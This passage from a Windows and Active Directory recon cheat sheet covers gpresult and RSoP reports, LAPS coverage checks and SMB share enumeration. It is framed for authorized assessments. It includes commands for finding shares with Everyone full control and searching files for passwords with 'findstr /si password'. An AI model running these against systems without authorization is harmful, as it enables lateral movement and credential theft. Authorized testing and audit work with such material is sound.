- **Use case:** Fast way to see what policy restrictions (or gaps) apply without needing RSAT or domain admin rights.
- **Example:**
  ```powershell
  gpresult /r
  ```
- **Explain:** Compare the applied GPOs against what you'd expect for this machine's OU - a workstation missing expected hardening GPOs, or unexpectedly receiving a privileged GPO, is worth noting.

### `Get-GPResultantSetOfPolicy` (detailed RSoP report)
- **What it does:** Generates a full Resultant Set of Policy (RSoP) report as an HTML file, covering every policy setting applied, not just the summary `gpresult /r` gives.
- **Use case:** Digging into *which* specific GPO set a setting you care about (e.g. a password policy or a Restricted Groups rule) when `gpresult /r` isn't detailed enough.
- **Example:**
  ```powershell
  Get-GPResultantSetOfPolicy -ReportType Html -Path C:\Users\Public\rsop.html
  ```
- **Explain:** Requires the GroupPolicy module (part of RSAT). Open the HTML report in a browser; it's organized by policy category and shows the winning GPO for each setting - useful for explaining *why* a setting is what it is.

### LAPS concept - what it is and why it matters for recon
- **What it does (concept):** Local Administrator Password Solution (LAPS) randomizes and rotates each domain-joined machine's local Administrator password, storing it as a confidential attribute on the computer object in AD, readable only by accounts explicitly delegated that right.
- **Use case:** Checking whether LAPS is deployed - and whether it's deployed *everywhere* - is standard AD recon, because its absence (or partial rollout) means a shared local admin password is likely reused across many machines, turning one compromised workstation into a fleet-wide pivot.
- **Explain:** A simple presence check is read-only: `Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwdExpirationTime | Where-Object { $_.'ms-Mcs-AdmPwdExpirationTime' -eq $null }` lists computers with no legacy-LAPS password attribute set (Windows LAPS uses `msLAPS-PasswordExpirationTime` instead - check both in mixed estates). Report machines missing LAPS coverage; do not attempt to read anyone else's LAPS passwords outside your own authorized access.

---

## 19. SMB/share deep enumeration

### `Get-SmbShare -Special $false`
- **What it does:** Lists only the non-default (non-administrative) SMB shares on a host - filtering out `C$`, `ADMIN$`, `IPC$` and similar built-ins.
- **Use case:** Cuts straight to the shares someone actually created on purpose, which is where interesting or misconfigured data tends to live.
- **Example:**
  ```powershell
  Get-SmbShare -Special $false | Select-Object Name, Path, Description
  ```
- **Explain:** `-Special $false` excludes shares Windows creates automatically. Follow up with `Get-SmbShareAccess -Name <share>` to see which security principals have what access on each one.

### `net view \\target` (classic share listing)
- **What it does:** Lists the shares a remote host is advertising, using the older `net` command - works even on very old systems or when PowerShell remoting cmdlets aren't available.
- **Use case:** Quick first look at a newly discovered host before deciding whether it's worth deeper enumeration.
- **Example:**
  ```powershell
  net view \\10.0.0.15
  ```
- **Explain:** Only shows shares the target allows to be enumerated anonymously or with your current credentials - a host can still have hidden (`$`-suffixed) or access-restricted shares that won't appear here.

### Hunting for interesting shares across many hosts
- **What it does:** Combines share listing with a permission-aware filter, to find shares worth manually reviewing instead of checking every host one by one.
- **Use case:** On a network with dozens or hundreds of hosts, manually browsing every share doesn't scale - look for permissions that stand out first.
- **Example:**
  ```powershell
  Get-SmbShare -Special $false | Where-Object { (Get-SmbShareAccess -Name $_.Name) | Where-Object { $_.AccountName -match 'Everyone|Authenticated Users' -and $_.AccessRight -eq 'Full' } }
  ```
- **Explain:** Flags shares where `Everyone` or `Authenticated Users` has `Full` control - a common and serious misconfiguration. Once you find a promising share, use `findstr /si password` (Section 5) or manual browsing to look for credentials or sensitive data; don't exfiltrate anything outside your approved scope.
